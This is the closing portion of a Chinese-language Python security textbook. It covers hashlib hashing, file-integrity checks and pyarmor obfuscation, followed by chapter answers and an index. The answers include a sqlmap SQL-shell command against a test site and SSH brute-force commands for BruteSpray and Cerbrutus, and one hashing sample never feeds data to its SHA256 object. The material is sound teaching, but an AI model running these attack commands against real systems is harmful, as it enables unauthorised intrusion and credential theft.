The password hash: 0cfa3fd33cea8a0edae7f6a4d29d2134174dbd
5fa7ad1d9840b53ba16350e1f5:87e9abcf3a544ac888b7fd0c68a306d7
Enter again the password for checking: password
Password is correct
```

我们将继续回顾其他 hashlib 方法。`new()` 方法返回一个实现指定（哈希）函数的哈希类的新对象，其第一个参数是包含哈希算法名称（md5、sha256 或 sha512）的字符串，第二个参数是表示包含数据的字节字符串：

```
>>> import hashlib
>>> hash = hashlib.new("hash_type", "string")
```

以下是使用 sha1 对密码进行哈希处理并打印结果的示例：

```
>>> import hashlib
>>> hash = hashlib.new("sha1", "password".encode())
>>> print(hash.digest(), hash.hexdigest())
b'[\xaa\xe4\xc9\xb9??\x06\x82%\x0bl\xf83\x1b~\xe6\x8f\xd8'
5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8
```

`digest()` 方法处理来自哈希对象的数据，并将其转换为字节加密对象，由 0 到 255 范围内的字节组成。`hexdigest()` 方法与 `digest()` 功能相同，但其输出是一个双倍长度的字符串，由十六进制字符组成。

此模块还提供了 `update()` 方法，该方法通过添加新字符串来更新哈希对象。以下指令与前一个等效：

```
>>> hash = hashlib.sha1()
>>> hash.update(b"password")
>>> print(hash.digest(), hash.hexdigest())
b'[\xaa\xe4\xc9\xb9??\x06\x82%\x0bl\xf83\x1b~\xe6\x8f\xd8'
5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8
```

当你需要加密大量数据时，使用 `update()` 方法非常普遍，因为你可以分部分应用加密。

以下示例尝试计算文件内容的哈希值。你可以在 hashlib 文件夹内的 `get_hash_from_image.py` 文件中找到以下代码：

```
import hashlib
md5 = hashlib.new("md5")
sha256 = hashlib.new("sha256")
with open("python-logo.png", "rb") as some_file:
    md5.update(some_file.read())
    print("MD5:",md5.hexdigest())
    print("SHA256:",sha256.hexdigest())
```

在执行上述脚本时，我们可以在输出中看到使用文件 `python-logo.png` 内容计算的 MD5 和 SHA256 哈希值。

```
$ python get_hash_from_image.py
MD5: 7cbb8b7f3ec73ce6716fedaa4d63f6ce
SHA256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
```

最后，此模块包含一个名为 `hashlib.algorithms_guaranteed` 的集合，它提供了该模块支持的所有语言版本中都存在的算法名称。因此，通过以下代码，我们可以测试每个函数的效率：

```
>>> for algorithm in hashlib.algorithms_guaranteed:
...     print(algorithm)
...
blake2s
blake2b
sha512
shake_128
md5
sha3_224
sha256
sha1
sha384
sha224
shake_256
sha3_512
sha3_384
sha3_256
```

既然我们已经介绍了 hashlib 模块，我们将继续使用此模块分析文件的完整性。

## 检查文件的完整性

hashlib 模块提供的另一个可能性是能够检查文件的完整性。哈希值可用于验证两个文件是否相同，以及文件内容是否未被损坏或更改。

以下脚本允许你使用可用的算法（如 MD5、SHA1 和 SHA256）获取任何文件的哈希值。你可以在 hashlib 文件夹内的 `checking_file_integrity.py` 文件中找到以下代码：

```
import hashlib
file_name = input("Enter file name:")
file = open(file_name, 'r')
data = file.read().encode('utf-8')
for algorithm in hashlib.algorithms_available:
    hash = hashlib.new(algorithm)
    hash.update(data)
    try:
        hexdigest = hash.hexdigest()
    except TypeError:
        hexdigest = hash.hexdigest(128)
    print("%s: %s" % (algorithm, hexdigest))
```

上述脚本返回用户输入文件的哈希值，应用 hashlib 提供的不同算法。以下可能是上述脚本的执行，我们正在使用 hashlib 中可用的算法检查文件的哈希值：

```
$ python checking_file_integrity.py
Enter file namechecking_file_integrity.py
blake2b:
9dbf0c181f542a52194266c10f1e1ffce6e2c7060a930b0ee7fccc6751765febff90df9db1
abf6a9af91df51ee2724322bbc9f9769aee0a74eff32eddb704802
md4: e006d9971b840ecd3ef7e3a6938da35b
sha256: e0cab8d2f0fee4c40db05c6b165eaa6ea79550d1f5d66c4e88b700157a06bf36
whirlpool:
19e2dd7aa3becb4128abb9adb883c0c129b1d9b174688f68ea101a6f3480ead37f7db970d3b
14d3bca62648b7793d47bcfc5505a8d6beb05c67a88d8999e205a
sha1: 4e4186b1bfc4616ac7d511a5752a21cbd69f0844
sha3_224: a651392a9206cc8ba8573832a846a880cd9d493872b7b7ff8fe02ae1
sha3_384:
a02b7c1e08d629250374375055dca7c644b8c2327c0100c8dd45ba6b94c62be2b6ba7cfca3
faf446ef108a165ed3e2b0
sha3_256: 4d168d5bf6d0df4b6f50bfff413760f1837b5a4434034b133acb27ff44bbe4bf
blake2s: 35611f928b68c5a54c0e8bc86a3e8b1b1f6c8ad0a9180a46d4470fbcc38bd8e5
sha512_256:
5c4ebfaac78c36dc7f80858fd373653e1011fa83c0a483986a4daf35efb2adcf
...
```

在本节中，我们回顾了用于以安全方式生成密码以及使用不同哈希算法验证文件完整性的主要模块。

## 用于代码混淆的 Python 工具

在本节中，我们将回顾 Python 提供的一些用于代码混淆的工具。

代码混淆是一种隐藏程序或应用程序原始源代码并使其难以阅读的技术。这种技术通常用于编写恶意代码，使得防病毒系统无法检测到。在用于混淆 Python 代码的主要工具中，我们可以重点介绍 pyarmor。总的来说，混淆使代码难以理解。

## 使用 pyarmor 进行代码混淆

Pyarmor (https://github.com/dashingsoft/pyarmor) 是 Python 中最常用的代码混淆工具之一。你可以使用上述 GitHub 仓库的源代码或使用以下命令安装它：

```
$ pip install pyarmor
```

Pyarmor 提供以下执行选项：

```
$ pyarmor -h
usage: pyarmor [-h] [-v] [-q] [-d] [--home HOME] [--boot BOOT] ...
PyArmor is a command line tool used to obfuscate python scripts,
bind obfuscated scripts to fixed machine or expire obfuscated scripts.
optional arguments:
  -h, --help            show this help message and exit
  -v, --version         show program's version number and exit
  -q, --silent          Suppress all normal output
  -d, --debug           Print exception traceback and debugging message
  --home HOME           Change pyarmor home path
  --boot BOOT           Change boot platform
```

最常用的 pyarmor 命令是：

```
obfuscate (o)
    Obfuscate python scripts
licenses (l)
    Generate new licenses for obfuscated scripts
pack (p)
    Pack obfuscated scripts to one bundle
init (i)
    Create a project to manage obfuscated scripts
config (c)
    Update project settings
build (b)
    Obfuscate all the scripts in the project
info
    Show project information
check
    Check consistency of project
hdinfo
    Show all available hardware information
benchmark
    Run benchmark test in current machine
register
    Make registration keyfile work
download
    Download platform-dependent dynamic libraries
runtime     Generate runtime package separately
help         Display online documentation
See "pyarmor <command> -h" for more information on a specific command.
More usage refer to https://pyarmor.readthedocs.io
```

为简化起见，这是要混淆的代码，你可以在混淆文件夹内的 `code_obfuscate.py` 文件中找到它：

```
def main():
    print("Hello World!")
if __name__ == "__main__":
    main()
```

我们可以使用以下命令混淆上述代码：

```
$ pyarmor obfuscate code_ofuscate.py
INFO     PyArmor Trial Version 7.6.1
INFO     Python 3.8.8
INFO     Target platforms: Native
INFO     Source path is "/home/linux/Descargas/chapter14/obfuscation"
INFO     Entry scripts are ['code_ofuscate.py']
INFO     Use cached capsule /home/linux/.pyarmor/.pyarmor_capsule.zip
INFO     Search scripts mode: Normal
INFO     Save obfuscated scripts to "dist"
```

通过对上述代码执行混淆选项，该过程会生成一个名为 `dist` 的新文件夹，其中包含以下混淆后的代码。

```
from pytransform import pyarmor_runtime
pyarmor_runtime()
__pyarmor__(__name__, __file__, b'\x50\x59\x41\x52\x4d\x4f\x52\x00\x00\x03\x08\x00\x55\x0d\x0d\x0a\x09\x33\xe0\x02\x00\x00\x00\x00\x01\x00\x00\x00\x40\x00\x00\x00\x89\x0e\x00\x00\x00\x00\x00\x18\x2f\x7c\xb0\x75\x45\xeb\x44\x9b\x41\x2f\x3b\x0e\x8f\x69\x64\x7a\x00...', 2)
```

如果你尝试使用混淆后的代码执行该脚本，你可以看到预期的输出。

```
$ python dist/code_ofuscate.py
Hello World!
```

此工具提供的另一种可能性是，我们可以通过一个可以部署在本地机器上的 Web 应用程序来运行它。为此，我们可以从以下仓库下载源代码：https://github.com/dashingsoft/pyarmor-webui。

我们可以使用以下命令安装它：

```
$ pip install pyarmor-webui
```

安装后，我们可以使用以下命令执行 Web 服务器：

```
$ pyarmor-webui
INFO     Data path: /home/linux/.pyarmor
INFO     Serving HTTP on 127.0.0.1 port 9096 ...
```

服务器启动后，我们可以从浏览器访问以下 URL：http://localhost:9096。在下面的截图中，我们可以看到该 Web 应用程序的主页：

![](img/94718076aff7986b25e38f5571b77c9e_555_0.png)

选择**混淆脚本向导**选项后，界面提供了选择源代码路径和要混淆脚本的功能。

![](img/94718076aff7986b25e38f5571b77c9e_556_0.png)

*图 14.2：混淆脚本向导路径选择器*

需要牢记的是，代码混淆也有其缺点；例如，当执行过程中出现缺陷时，可能会导致错误识别变得复杂。这是因为应用混淆后，所有方法都会被修改，寄存器也会受到影响，使得使用后者来识别错误变得更加困难。

总的来说，在代码安全方面，混淆可以成为技术公司保护其代码的重要手段之一。但这并非唯一可用的方法。此时，必须记住，仅依赖隐晦性来保障安全是不可取的，认为软件代码只要经过混淆就是安全的想法也是错误的。这类技术应通过应用最佳实践、既定流程和特定的安全实施来加以补充。

## 总结

本章的目标之一是了解 `pycryptodome` 和 `cryptography` 模块，它们允许我们使用 AES 和 DES 算法加密和解密信息。我们还分析了一些允许我们在 Python 中应用代码混淆的工具。

本章所学的一切，对于开发者来说，在需要使用模块来更轻松地为我们的应用实施加密和隐写技术时，可以提供有用的替代方案。

在结束本书之前，我想强调，你应该更深入地学习你认为最重要的主题。每一章都涵盖了基本思想。以此为起点，你可以利用*延伸阅读*部分来寻找更多信息的资源。

## 问题

在结束之际，这里有一系列问题供你测试对本章内容的掌握程度。你可以在*附录*的*评估*部分找到答案：

1.  哪种算法类型使用两个不同的密钥，一个用于加密，另一个用于解密？
2.  我们可以使用 `pycryptodome` 模块中的哪个包进行非对称加密？
3.  我们可以使用 `cryptography` 模块中的哪个包进行对称加密？
4.  `cryptography` 模块的哪个类为对称加密提供了密码包？
5.  哪种算法用于从密码派生加密密钥？

## 延伸阅读

你可以使用以下链接查找有关所提及工具的更多信息，以及一些引用模块的官方 Python 文档链接：

-   **Cryptography 文档**：https://cryptography.io/en/latest。
-   **PyCryptodome 文档**：https://pycryptodome.readthedocs.io/en/latest。
-   **bcrypt**：https://pypi.org/project/bcrypt。这是一个允许用户生成密码哈希的库。
-   **secrets**：https://docs.python.org/3/library/secrets.html#module-secrets。用于生成适用于管理数据（如密码和安全令牌）的密码学强随机数。
-   **hashlib 模块**：https://docs.python.org/3.10/library/hashlib.html。
-   **hash-identifier**：https://github.com/blackploit/hash-identifier。这是一个用于识别用于加密数据的不同类型哈希的 Python 工具。

## 加入我们的 Discord 社区

加入我们社区的 Discord 空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_558_0.png)

# 15

## 评估 — 章节末尾问题的答案

在接下来的页面中，我们将提供本书每章末尾练习问题的答案，并给出正确答案。

### 第 1 章 — 使用 Python 脚本

1.  Python 字典数据结构提供了一个哈希表，可以存储任意数量的 Python 对象。字典由包含键和值的项对组成。
2.  `list.append(value)`, `list.extend(values)`, `list.insert(location, value)`
3.  使用上下文管理器方法，`with` 语句即使在引发异常时也会自动关闭文件。使用这种方法，我们有一个优势，即文件会自动关闭，我们不需要调用 `close()` 方法。
4.  `BaseException`
5.  `virtualenv` 和 `venv`

### 第 2 章 — 系统编程包

1.  操作系统 (`os`) 模块。
2.  `subprocess.run()` 方法会阻塞主进程，直到在子进程中执行的命令完成，而使用 `subprocess.Popen()`，你可以继续并行执行父进程任务，根据需要调用 `subprocess.communicate` 来传递或从线程接收数据。
3.  `concurrent.futures` 模块提供了 `ThreadPoolExecutor` 类，该类提供了一个异步执行任务的接口。这个类将允许我们回收现有线程，以便我们可以将新任务分配给它们。
4.  我们可以使用 `is_alive()` 方法来确定线程是否仍在运行或已经完成。此外，它还提供了处理多个线程的能力，每个线程独立运行而不影响其他线程的行为。
5.  `threading.get_ident()`

### 第 3 章 — Socket 编程

1.  `socket.accept()` 用于接受来自客户端的连接。此方法返回两个值：`client_socket` 和 `client_address`，其中 `client_socket` 是一个用于通过连接发送和接收数据的新 socket 对象。
2.  这些是我们可以用来发送和接收数据的方法：
    -   `socket.sendto(data, address)` 用于将数据发送到给定地址。
    -   `socket.send(bytes)` 用于将字节数据发送到指定目标。
    -   `socket.sendto(data, address)` 用于将数据发送到给定地址。
    -   `socket.recv(buflen)` 用于从 socket 接收数据。方法参数指示它可以接收的最大数据量。
    -   `socket.recvfrom(buflen)` 用于接收数据和发送者的地址。
3.  `sock.connect_ex((ip_address, port))` 方法用于检查我们正在分析的 IP 地址中特定端口的状态。
4.  TCP 和 UDP 之间的主要区别在于 UDP 不是面向连接的。这意味着无法保证我们的数据包会到达目的地，并且如果传输失败，也不会有错误通知。TCP 和 UDP 之间的另一个重要区别是 TCP 比 UDP 更可靠，因为它会检查错误并确保数据包按正确顺序传递给通信应用程序。
5.  我们可以使用 `http.server` 模块的 `HTTPServer` 和 `BaseHTTPRequestHandler` 类来实现一个接受 GET 请求的 HTTP 服务器作为基础。例如，`from http.server import HTTPServer, BaseHTTPRequestHandler`。

### 第 4 章 — HTTP 编程和 Web 认证

1.  `response = requests.post(url, data=data)` 和 `response = urllib.request.urlopen(url, data_dictionary)`
2.  使用以下方法：`response.request.headers.items()` 和 `response.headers.items()`。
3.  OAuth 协议具有以下角色：
    -   **资源所有者**：资源所有者是授权给定应用程序访问其帐户并能够执行某些任务的用户。
    -   **客户端**：客户端是想要访问该用户帐户的应用程序。
    -   **资源服务器**：资源服务器是存储用户帐户的服务器。
    -   **授权服务器**：授权服务器负责处理授权请求。
4.  HTTP 摘要认证机制使用 MD5 来加密用户、密钥和域的哈希值。
5.  `User-Agent` 头部。

### 第 5 章 — 分析网络流量和数据包嗅探

1.  `scapy> pkts = sniff (iface = "eth0", count = n)`，其中 `n` 是数据包的数量。
2.  `scapy> sr1(IP(dst=host)/TCP(dport=port), verbose=True)`
3.  `IP/UDP/sr1`
4.  `send()` 发送第 3 层数据包，`sendp()` 发送第 2 层数据包。
5.  `prn` 参数将出现在许多其他函数中，如文档所示，它指的是一个作为输入参数的函数。这是一个例子：`>>> packet=sniff(filter="tcp", iface="eth0", prn=lambda x: x.summary())`。

## 第6章 – 使用OSINT工具从服务器收集信息

1.  在设置部分，配置了与第三方平台的集成，其中包括Shodan、Hunter.io、Haveibeenpwned、ipinfo.io、phishtank和Robtex等工具，以及其他许多工具。
2.  Web Fuzzer是一种工具，允许你测试网站上哪些路由是活跃的，哪些不是。它的工作方式是通过测试随机URL并发送信号来查看它们是否有效。
3.  dnspython模块提供了`dns.resolver()`方法，允许你从域名中查找多条记录。该函数接受域名和记录类型作为参数。`response NS = dns.resolver.query('domain_name','NS')`。
4.  FuzzDB是一个项目，我们可以在其中找到一组文件夹，这些文件夹包含在多次渗透测试（主要是在Web环境中）中收集的已知攻击模式。FuzzDB的类别被分隔到不同的目录中，这些目录包含可预测的资源定位模式，即使用恶意有效载荷或易受攻击的路由来检测漏洞的模式。
5.  我们可以使用`requests`模块，利用我们在MSSQL.txt文件中可以找到的不同攻击字符串，对一个域名发起请求。

## 第7章 – 与FTP、SFTP和SSH服务器交互

1.  ```python
    with open(DOWNLOAD_FILE_NAME, 'wb') as file_handler:
        ftp_cmd = 'RETR %s' %DOWNLOAD_FILE_NAME
        ftp_client.retrbinary(ftp_cmd,file_handler.write)
    ```
2.  ```python
    ssh = paramiko.SSHClient()
    ssh.connect(host, username='username', password='password')
    ```
3.  ```python
    ssh_session = client.get_transport().open_session()
    ```
4.  要在目标主机上运行任何命令，我们需要通过传递命令作为其参数来调用`exec_command()`方法。我们可以使用以下指令：
    ```python
    ssh_client = paramiko.SSHClient()
    ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ssh_client.load_system_host_keys()
    ssh_client.connect(hostname, port, username, password)
    stdin, stdout, stderr = ssh_client.exec_command(command)
    ```
5.  ```python
    ssh_client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    ```

## 第8章 – 使用Nmap扫描器

1.  ```python
    portScanner = nmap.PortScanner()
    ```
2.  ```python
    portScannerAsync = nmap.PortScannerAsync()
    ```
3.  ```python
    self.portScannerAsync.scan(hostname, arguments="-A -sV -p"+port, callback=callbackResult)
    ```
4.  ```python
    self.portScanner.scan(hostname, port)
    ```
5.  执行扫描时，我们可以指定一个额外的回调函数参数，在其中定义扫描结束后要执行的函数。

## 第9章 – 与漏洞扫描器交互

1.  ```python
    connection = UnixSocketConnection(path=path)
    ```
2.  ```python
    from gvm.protocols.gmp import Gmp
    gmp.authenticate('username', 'password')
    ```
3.  ```python
    scanID = zap.spider.scan(target)
    ```
4.  ```python
    with open("report.html", "w") as report_file:
        report_file.write(zap.core.htmlreport())
    ```
5.  ```python
    scanID = zap.ascan.scan(target)
    ```

## 第10章 – 与Web应用程序中的服务器漏洞交互

1.  跨站脚本攻击（XSS）允许攻击者在受害者的浏览器中执行脚本，从而劫持用户会话或将用户重定向到恶意网站。
2.  SQL注入是一种利用未经验证的输入漏洞来窃取数据的技术。基本上，它是一种代码注入技术，攻击者通过它执行恶意的SQL查询来控制Web应用程序的数据库。
3.  通过执行以下命令，我们可以获得一个交互式shell，使用SQL查询语言与数据库进行交互：`$ sqlmap -u 'http://testphp.vulnweb.com/listproducts.php?cat=1' --sql-shell`。
4.  http-sql-injection
5.  Fuzzing技术。

## 第11章 – 从漏洞数据库获取信息

1.  漏洞利用是利用错误、故障或弱点的软件或脚本片段，旨在导致系统或应用程序中出现不需要的行为，允许恶意用户强制改变其执行流程，并有可能被随意控制。
2.  CVSS代码提供了一套标准标准，使得确定哪些漏洞更可能被成功利用成为可能。CVSS代码引入了一个漏洞评分系统，考虑了一组标准化且易于衡量的标准。
3.  漏洞通过通用漏洞和暴露（CVE）代码格式进行唯一标识，该格式由MITRE公司创建。此代码允许用户以更客观的方式理解程序或系统中的漏洞。
4.  CVE Details (https://www.cvedetails.com) 是一项服务，你可以在其便捷的图形界面中找到有关常见漏洞的数据。该网站按供应商、产品、注册日期和漏洞类型对其类别进行组织。
5.  ```python
    import vulners
    vulners_api=vulners.Vulners(api_key="<API_KEY>")
    references=vulners_api.get_bulletin_references("CVE_identifier")
    ```

## 第12章 – 从文档、图像和浏览器中提取地理位置和元数据

1.  ```python
    geolite2.lookup(ip_address)
    ```
2.  PyPDF2模块提供了提取文档信息以及加密和解密文档的功能。要提取元数据，我们可以使用`PdfFileReader`类和`getDocumentInfo()`方法，它们返回一个包含文档数据的字典。
3.  PIL.ExifTags用于获取图像的EXIF标签信息，使用图像对象的`_getexif()`方法，我们可以提取存储在图像中的标签。
4.  places.sqlite数据库和moz_historyvisits表
5.  History数据库和downloads表。

## 第13章 – 用于暴力破解攻击的Python工具

1.  `$ python pydicator.py -plug scratch <domain> -o output.txt`
2.  `$ psudohash.py -w "word_list" --common-paddings-after`
3.  BruteSpray是一个用Python编写的脚本，具有使用Nmap端口扫描器搜索主机和开放端口的能力。
    `$ python brutespray.py --file nmap_output.xml -t 5 -T 2`
4.  `$ python cerbrutus.py <domain> SSH -U "user" -P wordlists/fasttrack.txt -t 10`
5.  Pyminizip
    ```python
    compress("/srcfile/path.txt", "file_path_prefix", "/distfile/path.zip", "password", int(compress_level))
    ```

## 第14章 – 密码学与代码混淆

1.  公钥算法使用两个不同的密钥：一个用于加密，另一个用于解密。该技术的用户发布他们的公钥，同时将私钥保密。这使得任何人都可以使用他们的公钥加密消息发送给他们，而只有作为私钥持有者的他们才能解密。
2.  ```python
    from Crypto.PublicKey import RSA
    ```
3.  fernet包是对称加密的一种实现，保证加密消息在没有密钥的情况下无法被篡改或读取。以下是其使用示例：`from cryptography.fernet import Fernet`。
4.  `cryptography.hazmat.primitives.ciphers.Cipher`
5.  基于密码的密钥派生函数2（PBKDF2）。对于cryptography模块，我们可以使用包`from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC`。

## 加入我们的Discord社区

加入我们社区的Discord空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_566_0.png)

![](img/94718076aff7986b25e38f5571b77c9e_567_0.png)

packt.com

订阅我们的在线数字图书馆，可完全访问超过7,000本书籍和视频，以及行业领先的工具，帮助你规划个人发展并推进你的职业生涯。更多信息，请访问我们的网站。

## 为什么要订阅？

-   通过来自4,000多位行业专业人士的实用电子书和视频，减少学习时间，增加编码时间
-   通过专为你构建的技能计划来提升你的学习
-   每月获得一本免费电子书或视频
-   完全可搜索，便于访问重要信息
-   复制粘贴、打印和收藏内容

在 www.packt.com，你还可以阅读一系列免费技术文章，注册各种免费新闻通讯，并获得Packt书籍和电子书的独家折扣和优惠。

## 您可能感兴趣的其他书籍

如果您喜欢本书，您可能也会对 Packt 出版的以下其他书籍感兴趣：

![](img/94718076aff7986b25e38f5571b77c9e_569_0.png)

**精通 Python 网络（第四版）**

Eric Chou

ISBN: 9781803234618

- 使用 Python 与网络设备交互
- 了解 Docker 作为可用于开发和部署的工具
- 使用 Python 和各种其他工具从网络获取信息
- 学习如何使用 ELK 进行网络数据分析
- 利用 Flask 并构建高级 API 以与内部应用程序交互
- 探索 Python 3 中新的 AsyncIO 特性及其概念
- 探索测试驱动开发概念，并使用 PyTest 驱动代码测试覆盖率
- 了解如何将 GitLab 与网络中的 DevOps 实践结合使用

![](img/94718076aff7986b25e38f5571b77c9e_570_0.png)

## 精通 Palo Alto 网络（第二版）

Tom Piens

ISBN: 9781803241418

- 探索 Web 界面和命令行的使用方法
- 发现核心技术，并了解如何在网络中最大化您的潜力
- 识别配置安全策略时的最佳实践和重要注意事项
- 通过 Web 界面或命令行界面连接到新启动的设备或虚拟机
- 使用基本但严格的配置启动并运行您的防火墙
- 通过设置 SSL 解密深入了解加密会话
- 排查常见问题，并深入分析流量分析
- 为远程工作人员以及站点到站点 VPN 配置 GlobalProtect VPN

## Packt 正在寻找像您这样的作者

如果您有兴趣成为 Packt 的作者，请访问 authors.packtpub.com 并立即申请。我们已经与成千上万的开发者和技术专业人士合作，就像您一样，帮助他们与全球技术社区分享他们的见解。您可以提交通用申请，申请我们正在招募作者的特定热门话题，或者提交您自己的想法。

## 分享您的想法

现在您已经完成了 *《Python 安全与网络（第三版）》*，我们很想听听您的想法！如果您是从亚马逊购买的本书，请点击此处直接前往本书的亚马逊评论页面，分享您的反馈或在您购买本书的网站上留下评论。

您的评论对我们和技术社区都很重要，将帮助我们确保提供高质量的内容。

## 索引

**A**

- AAAA 记录 227
- acunetix 服务 366
- 地址解析协议 (ARP) 191
- 高级加密标准 (AES) 503
    - 用于文件加密 505-508
    - 使用 503-505
- Aiodnsbrute
    - 参考链接 476
- 匿名 FTP 扫描器
    - 使用 Python 构建 255-258
- Apache Tomcat 378
- ARP 欺骗攻击
    - 使用 scapy 检测 198, 199
- 非对称密码 500
- 非对称加密 498
- 异步扫描
    - 实现 300-304
    - 使用 python-nmap 294
- Asyncio 模块
    - 参考链接 476
- 认证机制，HTTP 协议
    - 基本认证 138
    - 持有者认证 138
    - 摘要认证 138
- AutoAddPolicy
    - 使用 263, 265

**B**

- BinaryEdge 搜索引擎 217, 218
    - URL 217
- Blackbird 215, 216
    - URL 215
- 暴力破解攻击
    - 字典构建器 468
    - 针对密码压缩文件执行 491-494
    - 针对 Web 应用程序执行 482
    - 针对压缩文件执行 487
    - 使用 BruteSpray 执行 479, 480
    - 使用 Cerbrutus 执行 481, 482
    - Python 中的工具 476
- 暴力破解字典
    - 使用 pydictor 生成 468-474
- BruteSpray
    - 使用其执行暴力破解攻击 479, 480
- builtwith
    - URL 448

**C**

- Censys 211
- Cerbrutus
    - 使用其执行暴力破解攻击 481, 482
- 证书颁发机构 (CA) 258
- Chrome 取证
    - 使用 Hindsight 460-463
    - 使用 Python 456-459
- 密码块链接 (CBC) 503
- ciphers 包
    - 用于对称加密 517-519
- CMSmap 375
    - 参考链接 375
    - 使用 375, 376
- CNAME 记录 227
- 代码混淆 526
    - 使用 pyarmor 527-530
- 命令
    - 使用 subprocess 模块执行 53-59
    - 使用 paramiko 模块运行 266-268
- 常见漏洞和暴露 (CVE) 337, 405
    - 参考链接 408
- 通用漏洞评分系统 (CVSS) 324, 358
- 内容管理系统 (CMS) 374
- 上下文管理器
    - 用于执行 ThreadPoolExecutor 71, 72, 73
- 跨站请求伪造 (CSRF) 350
- 跨站脚本 (XSS) 漏洞 368
    - 反射型 XSS 365
    - 测试 368-374
    - XSS DOM 365
    - XSS 持久型或存储型 365
- crt.sh 212
- Crypto 101
    - URL 497
- Crypto.Cipher 包 500
    - 非对称密码 500
    - 混合密码 500
    - 对称密码 500
- 密码学 498
- 密码学算法
    - 非对称密码学 498
    - 哈希函数 498
    - 带密钥的哈希函数 498
    - 对称密码学 498
- cryptography 模块 512, 513
    - 优点 513
    - 参考链接 260, 512
- CTR 517
- CVE Details
    - URL 413

**D**

- 数据结构 4
- Debian Linux
    - 在其上执行 SSH 服务器 258, 259
- 依赖项
    - 管理 36
    - 在 Python 项目中管理 36
- DES 算法 501
    - 使用其解密和加密数据 501, 502
- Python 脚本开发环境 39
    - PyCharm 40, 41
    - PyCharm，调试 41, 42
    - Python IDLE，调试 39, 40
- 字典攻击 253
- DnsDumpster 213
- dnspython 模块 227
- DNSPython 模块 227-232
- DNSRecon 232-236
- DNS 服务器
    - DNS 协议 226
    - DNSPython 模块 227-232
    - DNSRecon 232-236
    - 使用 DNSPython 和 DNSRecon 获取信息 226
- Docker compose
    - 参考链接 482
- 域名服务器 (DNS) 226
- dorks 216, 218
- Dorks hunter 220, 221
    - URL 220
- DoS（拒绝服务） 198
- dpkt 1.9.8
    - 安装链接 432

**E**

- 电子密码本 (ECB) 503
- 异常
    - 使用 urllib.request 处理 124
    - 使用 requests 管理 137
- 异常管理 23-28
- 可交换图像文件格式 (EXIF) 438, 439
    - 从图像获取数据 439-443
- ExifRead
    - 参考链接 442
- EXIF 标签 438
- 漏洞利用 407
- 可扩展元数据平台 (XMP) 445

**F**

- 虚假 ARP 攻击
    - 使用 scapy 检测 199-201
- fernet 包 513
    - 用于对称加密 513-516
    - 参考链接 513
- 文件加密
    - 使用 AES 505-508
- 文件完整性
    - 使用 hashlib 模块检查 525, 526
- 文件系统
    - 处理文件和目录 50, 51
    - 在 Python 中处理 49
    - 使用 Python 读取 ZIP 文件 52, 53
- 文件传输协议 (FTP) 248, 284
    - 用于传输文件 249-25
- Firefox 452
- Firefox 取证
    - 使用 Python 452-456
- firefox-profile
    - 参考链接 455
- fitz 447
- ftplib 248
    - 函数 252, 253
    - 参考链接 248
    - 用于暴力破解 FTP 用户凭据 253-255
- FTP 协议 248
    - 缺点 248
- FTP 服务器
    - 连接到 248
- 函数 13
- Fuxploider 401
    - 参考链接 401
    - 使用其检测漏洞 402
- FuzzDB 项目
    - 使用其识别可预测的登录页面 240, 241
    - 使用其发现 SQL 注入 241-243
    - 使用 238, 240
    - Wfuzz 244
- 模糊测试 236
    - 用于获取服务器中的易受攻击地址 236

**G**

- 伽罗瓦/计数器模式 (GCM) 503
- GeoIP2 Web 服务
    - 参考链接 430
- 地理位置信息
    - 提取 428, 429
    - 使用 Python 模块提取 430-437
- 全局解释器锁 (GIL) 66
- Google Chrome 456
- Google Dorks 207, 219
    - 使用其获取信息 218
- Google Hacking 207
- Google Hacking 数据库 (GHDB) 208
    - URL 219
- 图形用户界面 (GUI) 327

**H**

- 哈希函数 498
- hashlib 模块
    - 检查文件完整性 525, 526
    - 安全生成密钥 521-525
- Hindsight
    - 使用其进行 Chrome 取证 460-463
- HTTP 基本认证
    - 使用 requests 模块 138, 139
- HTTP 客户端
    - 使用 requests 构建 125-128
    - 使用 urllib.request 构建 116
- HTTP 摘要认证
    - 使用 requests 模块 139-142
- HTTP 协议 116, 117
    - 请求 116
    - 响应 116
    - urllib 模块 117-119
- HTTP 服务器
    - 在 Python 中实现 102, 103
    - 测试 103, 104
- 混合密码 500
- 超文本传输协议 (HTTP) 284

**I**

- 图像
    - 从图像获取 EXIF 数据 439-443
    - 从图像提取元数据 438
- 初始化向量 (IV) 属性 499
- 集成开发环境 (IDE) 39
- 互联网服务提供商 (ISP) 84
- IP 地理位置 API
    - 参考链接 428

**J**

- Java 服务器页面 (JSP) 378
- JSON Web 签名 (JWS) 149
- JSON Web 令牌 (JWT)
    - 在 Python 中实现 148
    - 工作原理 148-150

## K

Kali Linux
URL 389

Katana 220
URL 220

密钥派生函数
参考链接 516

带密钥的哈希函数 498

密钥
使用 hashlib 模块生成 521-525
使用 secrets 模块生成 520, 521

## L

列表 4

本地攻击 406

## M

Maltego 208, 209
URL 208

MaxMind
URL 430

MaxMindDB 读取器扩展
参考链接 430

成员函数 14

消息认证码 (MACs) 498

元数据
从图像中提取 438
从 PDF 文档中提取 443
从网络浏览器中提取 452
使用 PyMuPDF 提取 447, 448
使用 PyPDF2 提取 443-447

中间人攻击 (MITM) 198

模块 28-31
在 Python 中导入 29
从中获取信息 30

多线程
在 Python 中 68

MX 记录 227

## N

国家漏洞数据库计算器
参考链接 359

国家漏洞数据库 (NVD) 405, 412, 413
参考链接 408

Netcat
URL 94

网络取证
使用 scapy 196, 197

网络请求
socket 包 78

网络套接字
在 Python 中 78, 79

网络漏洞测试 (NVTs) 336, 337

Nmap
端口 287
端口扫描 284
扫描类型 284-287
用于提取信息 290-293

nmap -h 选项命令
参考链接 287

Nmap 端口扫描器
使用其扫描 SQL 注入漏洞 396-398
使用其扫描 Tomcat 服务器漏洞 382-384

Nmap 扫描技术
sA (TCP ACK 扫描) 286
sF (TCP FIN 扫描) 286
sF (TCP XMAS 扫描) 286
sN (TCP NULL 扫描) 286
sT (TCP Connect 扫描) 285
sT (TCP Stealth 扫描) 285
sU (UDP 扫描) 286

**Nmap 脚本引擎 (NSE) 287, 305, 396**

**Nmap 脚本**
执行以发现服务 305-308
